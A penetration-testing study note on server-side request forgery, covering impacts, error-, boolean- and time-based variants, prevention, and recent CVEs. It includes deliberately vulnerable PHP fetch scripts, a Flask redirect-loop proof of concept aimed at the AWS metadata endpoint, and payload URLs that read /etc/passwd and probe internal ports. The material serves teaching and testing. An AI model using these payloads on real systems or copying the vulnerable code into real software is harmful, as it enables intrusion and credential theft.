# Server-Side Request Forgery

Server-Side Request Forgery (SSRF) is a web security vulnerability where an attacker manipulates a server-side application to make unauthorized HTTP requests to unintended locations, such as internal services or files. This exploits user-supplied URLs or inputs that the server fetches without proper validation, often bypassing firewalls or network restrictions.

Server-Side Request Forgery (SSRF) occurs when attackers trick servers into making unauthorized requests to internal or external resources, bypassing network protections like firewalls.

## SSRF Impacts

> Server-Side Request Forgery (SSRF) allows attackers to exploit server-trusted requests, leading to severe consequences like data leaks and system compromise.

### Read Files from Affected Server

- Attackers access local files using `file://` schemes, such as `file:///etc/passwd` on Linux or `file:///c:/windows/win.ini` on Windows, exposing credentials or configs. This bypasses direct file access restrictions since requests originate from the trusted server.

### Scan Local or External Networks

- SSRF probes ports and services on internal networks via private IPs (e.g., `http://127.0.0.1:22`), mapping infrastructure without direct access. Time-based or DNS interactions reveal live hosts, aiding lateral movement.

### Interact with Internal Systems

- Servers fetch data from non-routable back-ends like metadata services (e.g., AWS IMDS), extracting tokens or configs via `http://169.254.169.254`. This exploits trust relationships, enabling unauthorized API calls or database queries.

### Remote Code Execution (RCE)

- Chained SSRF triggers RCE by hitting vulnerable internal endpoints or uploading shells via exploited proxies. CVE-2025-61882 in Oracle E-Business Suite is the case usually cited here — but read the caveat below before repeating it: the SSRF-plus-CRLF chain comes from third-party analysis, while the NVD record itself classifies the flaw as improper authentication and never names SSRF.


## SSRF Classifications

### Error-Based SSRF

- Behavior changes based on existence of a resource:

> `200 OK` → resource exists
> `404` / `500` → resource does not exist

- Used for:

> internal path discovery
> port scanning

### Boolean-Based SSRF

- Script response differs slightly based on:

> Content size
> Response headers
>Output differences

- Used when errors are suppressed.

### Time-Based SSRF

- Useful when output is identical for all responses.

> Example:

- Open port returns fast

- Closed port returns slow

- Filtered port hangs

> Timing differences help determine:

- open / closed / filtered ports

- service behavior

## Redirect-Loop Disclosure — Making Blind SSRF Visible

The three classifications above all rely on *the target's own behaviour* — an error, a boolean differential, a timing gap. Shubham Shah (@shubs, SLCyber, June 2025) documented a fourth axis entirely: exploiting the *fetching HTTP client's own error-handling verbosity* to force a blind SSRF (one that fetches attacker-controlled content but never surfaces the body — for example, an endpoint that expects JSON back and just returns `Invalid JSON` on anything else) into disclosing the full response of an otherwise-unreachable target.

### The insight

Applications that follow redirects on a server-side fetch usually enforce a redirect-count ceiling (commonly around 30 hops) and otherwise handle 3xx status codes silently. Some libraries — notably libcurl-backed clients — are also unexpectedly verbose about *unhandled or deprecated* status codes: certain 3xx values (305, 306, 309, 310 and similar) are either reserved, deprecated, or simply undefined in libcurl's redirect-status handling. Driving an attacker-controlled redirect chain through those specific codes pushes the client into an error path it was never designed to hide — and that error path dumps the **entire accumulated trace of every hop**, headers and all, including the terminal response the application was trying to keep from you.

### The technique

1. Confirm the target follows redirects, and find its redirect ceiling by incrementing a counter until it stops following.
2. Confirm whether specific status codes (e.g. 401, 500) trigger verbose disclosure on this particular client — a 500 from a controlled endpoint may leak the full response, but there is usually no way to force a normally-200 metadata endpoint to answer with a 500 directly.
3. Instead of trying to force an error at the *final* hop, escalate through the redirect chain itself: build a redirector that increments the response status code on every hop it serves — `301`, then `302`, then continuing upward (`301 + redirect_count`) — until it crosses into the 305–310 band that the client's redirect handler cannot cleanly process. At that point the chain terminates in a normal `302` to the real internal target (e.g. AWS IMDS), and the client's own unhandled-status error path surfaces the accumulated header trace of every hop, plus the terminal `200 OK` from the real target — headers, `ETag`, `Last-Modified`, `Content-Encoding`, `Cache-Control` and all.

A minimal proof-of-concept redirector (Flask) demonstrates the shape of the escalation:

```python
from flask import Flask, redirect, request

app = Flask(__name__)

@app.route("/start")
def start():
    return redirect("/redir?count=0")

@app.route("/redir")
def redir():
    count = int(request.args.get("count", 0))
    if count >= 10:
        # Hand off to the real (internal) target with an ordinary 302
        return redirect("http://169.254.169.254/latest/meta-data/", code=302)
    status_code = 301 + count
    resp = app.response_class(status=status_code)
    resp.headers["Location"] = f"/redir?count={count + 1}"
    return resp

if __name__ == "__main__":
    app.run()
```

The confirmed leak in the original case study included the headers for the 305/306/307/308/309/310 hops **plus** the final 302 and the terminal target's 200 OK — exactly the response body and headers a blind SSRF setup is normally designed to withhold.

### Prerequisites

- An attacker-controlled redirect endpoint the vulnerable server will fetch.
- Redirect-following enabled, with a hop ceiling above the length of the escalation chain you build.
- A "chatty" HTTP client, in practice one backed by libcurl, whose error handling surfaces more than a generic failure on an unhandled status code.
- A reachable internal target to redirect to at the end of the chain (an internal API, cloud metadata service, etc.).

> [!note] No CVE, no named tool
> This is a client-behaviour technique rather than a vulnerability in a specific product — the original write-up does not name the target application, assign a CVE, or release a standalone tool; the PoC above reproduces the redirector shape described. Treat it as a detection technique to add to your SSRF toolkit rather than a payload to copy verbatim, and verify the specific client library's status-code handling on the target before relying on it.

## Common Attack Examples

- Accessing localhost admin pages: `?page=http://127.0.0.1/admin` to exploit trust in local requests.

- Loading remote malicious content: `?page=https://malicioussite.com/shell.php`.

- Bypassing filters with IP variants like 2130706433 (decimal for 127.0.0.1).

## Recent Trends

SonicWall's *2025 Cyber Threat Report* recorded a **452% increase in SSRF attacks between 2023 and
2024**, attributing much of the growth to automated tooling that generates bypass payloads at scale
and to the value of cloud instance-metadata endpoints as a target. Separately, threat-intelligence
reporting in March 2025 described coordinated scanning in which 400+ source IPs probed several
SSRF CVEs simultaneously, frequently chaining SSRF with path traversal to obtain a foothold.

> [!note] On statistics
> Vendor threat-report percentages measure that vendor's telemetry, not the internet. Treat the
> direction of travel — SSRF is being automated and industrialised — as the finding, not the exact
> figure.

## Notable Recent Vulnerabilities

Each row below was verified against its NVD record; the CWE column is the classification NVD
assigns, which does not always match the attack chain described in third-party write-ups.

| CVE | Product / affected versions | NVD classification | Published |
| :-- | :-- | :-- | :-- |
| [CVE-2025-59088](https://nvd.nist.gov/vuln/detail/CVE-2025-59088) | `kdcproxy` before 1.1.0 (and the RHEL 7-10 `python-kdcproxy`/`idm` packages) | CWE-918 Server-Side Request Forgery | 12 Nov 2025 |
| [CVE-2025-27888](https://nvd.nist.gov/vuln/detail/CVE-2025-27888) | Apache Druid before 31.0.2, and 32.0.0 | SSRF / XSS / open redirect via the management proxy | 20 Mar 2025 |
| [CVE-2025-61882](https://nvd.nist.gov/vuln/detail/CVE-2025-61882) | Oracle Concurrent Processing (E-Business Suite) 12.2.3-12.2.14 | CWE-287 Improper Authentication, CVSS 9.8 | 5 Oct 2025 |

**CVE-2025-59088** is the cleanest teaching example of the class: if `kdcproxy` receives a request
for a realm with no server addresses configured, it falls back to querying SRV records in the DNS
zone matching the requested realm name. An attacker who controls a DNS zone can publish SRV records
pointing at loopback or internal addresses and arbitrary ports, turning the proxy into a probe for
internal topology, firewall rules, and open ports. Deployments with `use_dns` explicitly set to
`false` are unaffected — a reminder that the vulnerable behaviour here is a *default*, not a bug in
the request parser.

> [!warning] On CVE-2025-61882
> Widely reported as a pre-authentication remote-code-execution chain in Oracle E-Business Suite
> involving SSRF and CRLF injection. That chain description comes from vendor and researcher
> analysis; the NVD record itself classifies it as improper authentication leading to takeover and
> does not name SSRF. Cite the chain as analysis, not as the advisory's own wording.

## Prevention

- Enforce allow lists for URLs, ports, and IPs; block private ranges and localhost variants like 127.1 or 2130706433. Segment networks, disable HTTP redirects, and use behavioral detection over deny lists, as AI tools bypass signatures. Migrate cloud metadata to IMDSv2 equivalents for session auth.

## PHP Configuration for SSRF

- The following settings in `/etc/php/7.3/apache2/php.ini` impact Server-Side Request Forgery (SSRF) risk:

```bash
vim /etc/php/8.2/apache2/php.ini
```

```bash
allow_url_fopen = On
allow_url_include = Off
```

- `allow_url_fopen = On`  

> Enables PHP functions such as `file_get_contents()` and `fopen()` to access URL objects, including remote HTTP and FTP resources. This increases the surface for SSRF if user input controls these requests.

- `allow_url_include = Off`  

> Disables the inclusion of remote files in PHP scripts using `include()` or `require()`, reducing risk of Remote Code Execution (RCE) from remote file inclusion attacks.

- After modifying these settings, restart Apache service to apply changes:

```bash
systemctl restart apache2.service
```

### Security Implications

- With `allow_url_fopen` enabled, unvalidated user input might lead to fetching or reading sensitive internal or external resources.

- Disabling `allow_url_include` prevents execution of remote code but does not fully mitigate SSRF risks.

- Additional input validation, URL allow-listing, and network segmentation are necessary to defend against SSRF attacks.

## SSRF Vulnerable Image Proxy

### ssrf.php

```bash
vim ssrf.php
```


```php
<?php
// SSRF VULNERABILITY: No input validation on $_GET['img_url']
if (isset($_GET['img_url'])){

    $url = $_GET['img_url'];  // Direct user input -> SSRF risk

    // # VULNERABLE: fopen() fetches ANY URL (http, file://, internal IPs) if allow_url_fopen=On
    $file = fopen($url, 'rb');  // Supports http://, https://, file://, localhost, private IPs

    // # Misleading: Always sends image/png header regardless of actual content
    header("Content-Type: image/png");  // CONTENT-BASED SSRF: Response reveals internal data

    // # Streams back whatever was fetched - images, HTML, /etc/passwd, phpinfo()
    fpassthru($file);  // Attacker sees raw response from internal services

}

// Fallback message when no img_url provided
echo 'Please enter image url';
?>
```

### Common SSRF-Prone PHP Functions

- These functions create SSRF vectors when fed untrusted input:

|Function|SSRF Risk|Why|
|---|---|---|
|`fopen()`|High|Supports multiple wrappers (http, file, php, ftp)|
|`fread()`|Medium|Reads arbitrary data after `fopen()`|
|`fsockopen()`|High|Low-level socket → port scanning|
|`curl_exec()`|High|Follows redirects, supports most protocols|
|`file_get_contents()`|High|Same wrappers as `fopen()`|

### Test Setup

- Local Python server for internal service simulation

```python3
python3 -m http.server --bind 127.0.0.1 8080
```

### Why is this vulnerable?

`fopen()` accepts any stream wrapper supported by PHP:

- http://

- https://

- ftp://

- php://

- file://

> This means the attacker can make the server request:

- internal network URLs

- local files (`file:///etc/passwd`)

-  internal services not exposed to the public

- endpoints behind firewalls


### How the Payloads Behave

- Local image fetch

```bash
?img_url=upload/1.png
```

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=upload/Sample-PNG.png
```

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=upload/5.png
```

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=https://www.armourinfosec.io/wp-content/uploads/2020/08/electronic-img-1-1-1.png
```

> The PHP script loads a local file from the server directory.

- External image fetch

```bash
?img_url=https://www.armourinfosec.com/wp-content/uploads/thegem-logos/logo_3b70cf15afddeb08af9f741446904b90_1x.png
```

> Server fetches the image from the internet → works normally.

- HTTP fetch to a webpage

```bash
?img_url=https://www.google.com/
```

> The script expects an *image*, but receives HTML, which gets output as PNG content type → browser shows corrupt image / download.
> This is evidence of SSRF functionality.

- Internal service discovery

```bash
?img_url=http://127.0.0.1:80
```

```bash
?img_url=http://127.0.0.1:443
```

```bash
?img_url=http://192.0.2.7:80
```

- Internal Network Access:

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=http://192.0.2.7/shell/phpinfo.php
```

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=http://192.0.2.7:80
```

- Localhost Abuse:

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=http://127.0.0.1:80
```

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=http://127.0.0.1:443
```

- Local File Disclosure:

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=file:///etc/passwd
```

- Arbitrary Content:

```bash
http://192.0.2.31/web-pentest/ssrf.php?img_url=https://www.google.com/
```

```bash
http://192.0.2.30/webpentest/ssrf.php?img_url=127.0.0.1:80
```

- These requests allow:
  
  - Port scanning

  - Internal service fingerprinting

  - Checking HTTP status differences (200/500/404)

- Local file read (LFI via stream wrapper)

```bash
?img_url=file:///etc/passwd
```

> If not blocked, the server reads the file and outputs it as “image/png”.


## Error-Based SSRF

### error-based-ssrf.php

```bash
vim error-based-ssrf.php
```

```php
<?php
// ERROR-BASED SSRF: Errors expose internal service existence
if (isset($_GET['img_url'])){

    $url = $_GET['img_url'];  // Direct user input -> SSRF risk

    // # VULNERABLE: fopen() fetches ANY URL if allow_url_fopen=On
    $file = fopen($url, 'rb');  // http://, file://, localhost, private IPs

    // # ERROR-BASED SSRF: PHP warnings reveal connection failures
    if (!$file) {
        // Connection errors (timeout, refused) indicate port status
        die("Error: Cannot open URL - " . error_get_last()['message']);
    }

    // # Always image/png - content type irrelevant for error-based
    header("Content-Type: image/png");

    // # Only streams if successful - errors show separately
    fpassthru($file);

} else {
    echo 'Please enter image url';
}
?>
```

### Error-Based SSRF Detection Technique

> Principle: PHP `fopen()` errors differ based on target reachability:

- Port 80 (web server) → Success → Image streams

```bash
http://192.0.2.31/web-pentest/error-based-ssrf.php?img_url=http://127.0.0.1:80
```
- Port 22 (SSH, closed) → "Failed to connect" → Error message

```bash
http://192.0.2.31/web-pentest/error-based-ssrf.php?img_url=http://127.0.0.1:22
```

- Port 3306 (MySQL, open) → Connection refused → Different error

```bash
http://192.0.2.31/web-pentest/error-based-ssrf.php?img_url=http://127.0.0.1:3306
```

- Unreachable host → Timeout → Slow "Connection timed out"

```bash
http://192.0.2.31/web-pentest/error-based-ssrf.php?img_url=http://10.0.0.999:80
```

### Error Message Examples

- `Connection refused` → Port open, service rejects HTTP

- `No route to host` → Host unreachable

- `Connection timed out` → Firewall drops packets

- `Failed to connect` → Generic network failure

> OPEN PORT (service exists):

```bash
Warning: fopen(http://127.0.0.1:22): failed to open stream:
Connection refused in /var/www/ssrf.php on line 8
```

> CLOSED PORT (no listener):

```bash
Warning: fopen(http://127.0.0.1:9999): failed to open stream:
Connection refused in /var/www/ssrf.php on line 8
```

> TIMEOUT (firewall blocks):

```bash
Warning: fopen(http://10.100.100.100:80): failed to open stream:
Connection timed out after 5 seconds in /var/www/ssrf.php on line 8
```

## Boolean-Based SSRF

### boolean-based-ssrf.php

```bash
vim boolean-based-ssrf.php
```

```php
<?php
// BOOLEAN-BASED SSRF: Response length/status reveals internal service existence
if (isset($_GET['img_url'])){

    $url = $_GET['img_url'];  // Direct user input -> SSRF risk

    // # VULNERABLE: fopen() fetches ANY URL if allow_url_fopen=On
    $file = fopen($url, 'rb');

    if ($file) {
        // # SUCCESS = TRUE (LONG response ~ internal content size)
        header("Content-Type: image/png");
        fpassthru($file);
        fclose($file);
        exit();  // Clean exit after successful fetch
    } else {
        // # FAILURE = FALSE (SHORT fixed response)
        header("Content-Type: text/html");
        echo "<h1>Image not found</h1>";  // ALWAYS 25 bytes
        exit();
    }

} else {
    echo 'Please enter image url';
}
?>
```

```bash
http://192.0.2.31/web-pentest/boolean-based-ssrf.php?img_url=upload/Sample-PNG.png
```

### Boolean-Based SSRF Detection Technique

> Principle: Fixed response patterns create TRUE/FALSE signals:

-  Port 80 OPEN → SUCCESS → Streams internal HTML (2KB+)

```bash
GET /boolean-based-ssrf.php?img_url=http://127.0.0.1:80
Response: 2048 bytes of HTML
```

- Port 22 OPEN → SUCCESS → Empty response or error page (100 bytes)

```bash
GET /boolean-based-ssrf.php?img_url=http://127.0.0.1:22
Response: 25 bytes "Image not found"
```

- Port 3306 OPEN → SUCCESS → MySQL banner (500 bytes)

```bash
GET /boolean-based-ssrf.php?img_url=http://127.0.0.1:3306
Response: 512 bytes binary data
```

### Boolean Response Patterns

| Internal Target | Response Size | Boolean Value | Interpretation |
|----------------|---------------|---------------|----------------|
| `127.0.0.1:80` | 2048 bytes | **TRUE** | Web server exists |
| `127.0.0.1:22` | 25 bytes | **FALSE** | No HTTP service |
| `127.0.0.1:3306` | 512 bytes | **TRUE** | MySQL responds |
| `10.0.0.999:80` | 25 bytes | **FALSE** | Host unreachable |

### Port Scanning with Boolean-Based SSRF

> Common boolean test pairs:

- 25 bytes = FALSE (no HTTP)

```bash
http://192.0.2.31/web-pentest/boolean-based-ssrf.php?img_url=http://127.0.0.1:22
```

- 2048 bytes = TRUE (web)

```bash
http://192.0.2.31/web-pentest/boolean-based-ssrf.php?img_url=http://127.0.0.1:80
```

-  1500 bytes = TRUE (admin exists)

```bash
http://192.0.2.31/web-pentest/boolean-based-ssrf.php?img_url=http://127.0.0.1/admin
```

-  25 bytes = FALSE (no test page)

```bash
http://192.0.2.31/web-pentest/boolean-based-ssrf.php?img_url=http://127.0.0.1/test
```


## Time-Based SSRF

### time-based-ssrf.php

```bash
vim  time-based-ssrf.php
```

```php
<?php
// TIME-BASED SSRF: Response delays expose internal service existence
if (isset($_GET['img_url'])){

    $url = $_GET['img_url'];  // Direct user input -> SSRF risk

    // # VULNERABLE: fopen() with default 30s timeout if allow_url_fopen=On
    $start_time = microtime(true);
    $file = fopen($url, 'rb', false, stream_context_create([
        'http' => ['timeout' => 5]  // 5s timeout for timing attacks
    ]));
    $end_time = microtime(true);
    $duration = round(($end_time - $start_time) * 1000, 0);  // ms

    if ($file) {
        // # FAST SUCCESS (~50ms) = OPEN HTTP service
        header("Content-Type: image/png");
        fpassthru($file);
        fclose($file);
    } else {
        // # SLOW FAILURES reveal service states:
        // 5000ms = TIMEOUT (firewall/host unreachable)
        // 100-500ms = CONNECTION REFUSED (port open, no HTTP)
        // <50ms = INSTANT FAIL (DNS/parsing error)
        header("Content-Type: text/html");
                echo "<h1>Image not found</h1>";
            }

} else {
    echo 'Please enter image url';
}
?>
```

```bash
http://192.0.2.31/web-pentest/time-based-ssrf.php?img_url=upload/Sample-PNG.png
```

### Time-Based SSRF Detection Technique

> Principle: Network stack timing reveals port/service status:

- Port 80 (HTTP) → 50ms → Streams content  OPEN HTTP

```bash
GET /time-based-ssrf.php?img_url=http://127.0.0.1:80
Response: Image + "50ms"
```

- Port 22 (SSH open) → 250ms "Connection refused" → Service exists

```bash
GET /time-based-ssrf.php?img_url=http://127.0.0.1:22
Response: "Image not found (250ms)"
```

- Port 9999 (closed) → 120ms "Connection refused" → No listener

```bash
GET /time-based-ssrf.php?img_url=http://127.0.0.1:9999
Response: "Image not found (120ms)"
```

- Firewall drop → 5000ms TIMEOUT → Host firewalled

```bash
GET /time-based-ssrf.php?img_url=http://10.0.0.999:80
Response: "Image not found (5000ms)"
```

### Timing Patterns by Service State

| Target | Response Time | Interpretation | Status |
|--------|---------------|----------------|--------|
| `127.0.0.1:80` | 20-100ms | HTTP success | HTTP |
| `127.0.0.1:22` | 100-500ms | Conn refused | SSH |
| `127.0.0.1:3306` | 150-400ms | Conn refused | MySQL |
| `127.0.0.1:9999` | <100ms | Instant fail | CLOSED |
| `10.0.0.999:80` | 5000ms | Timeout | FW DROP |

### Real-World Timing Attack Workflow

- Baseline localhost:80 (known HTTP = FAST)

```bash
curl -w "HTTP: %{time_total}s\n" "http://192.0.2.31/web-pentest/time-based-ssrf.php?img_url=http://127.0.0.1:80"
```

> HTTP: 0.045s

#### Test common services

- SSH: 0.234s → OPEN (refused HTTP but port listening)

```bash
curl -w "SSH: %{time_total}s\n" "http://192.0.2.31/web-pentest/time-based-ssrf.php?img_url=http://127.0.0.1:22"
```

- DB: 0.387s → OPEN MySQL

```bash
curl -w "DB: %{time_total}s\n" "http://192.0.2.31/web-pentest/time-based-ssrf.php?img_url=http://127.0.0.1:3306"
```

- Admin: 0.067s → HTTP SERVICE!

```bash
curl -w "Admin: %{time_total}s\n" "http://192.0.2.31/web-pentest/time-based-ssrf.php?img_url=http://127.0.0.1:8080/admin"
```

> Attacker maps entire internal network by timing signatures

## References

- [PortSwigger Web Security Academy — Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [OWASP Top 10:2021 — A10 Server-Side Request Forgery](https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/)
- [OWASP Cheat Sheet — Server-Side Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP WSTG — 4.7.19 Testing for Server-Side Request Forgery (WSTG-INPV-19)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery)
- [CWE-918 — Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html)
- [NVD — CVE-2025-59088 (`kdcproxy`)](https://nvd.nist.gov/vuln/detail/CVE-2025-59088)
- [NVD — CVE-2025-27888 (Apache Druid)](https://nvd.nist.gov/vuln/detail/CVE-2025-27888)
- [NVD — CVE-2025-61882 (Oracle E-Business Suite)](https://nvd.nist.gov/vuln/detail/CVE-2025-61882)
- [AWS — Use IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- [Google Cloud — VM metadata server](https://cloud.google.com/compute/docs/metadata/overview)
- [Microsoft Learn — Azure Instance Metadata Service](https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service)
- [Shubham Shah (SLCyber) — Novel SSRF Technique Involving HTTP Redirect Loops](https://slcyber.io/research-center/novel-ssrf-technique-involving-http-redirect-loops/)

---

## Related
- [[XML-eXternal-entity(XXE)-Injection]] — XXE enumerates SSRF as one of its attack types; the two vulnerabilities chain frequently
- [[HTTP-Host-Header-Attacks]] — the sibling folder contains Routing-Based-SSRF and SSRF-via-Flawed-Request-Parsing, both triggered through Host-header manipulation
- [[File-Inclusion-Vulnerability]] — LFI via `file://` wrappers and SSRF via the same wrappers share the server-side fetch primitive
- [[CRLF-injection]] — note cites CVE-2025-61882 as an "SSRF + CRLF injection" pre-auth RCE chain
- [[Web-Application-Penetration-Test]] — parent MOC
- Server-Side Request Forgery (Secure PHP) — the defensive twin: destination allowlisting, DNS re-resolution and redirect handling in PHP fetch code.
- SSRF in APIs — the same class reached through a JSON body, callback URL or webhook registration field.
- [[Blind-SSRF]] — the redirect-loop technique is a way to defeat exactly the no-read-channel case this note covers.
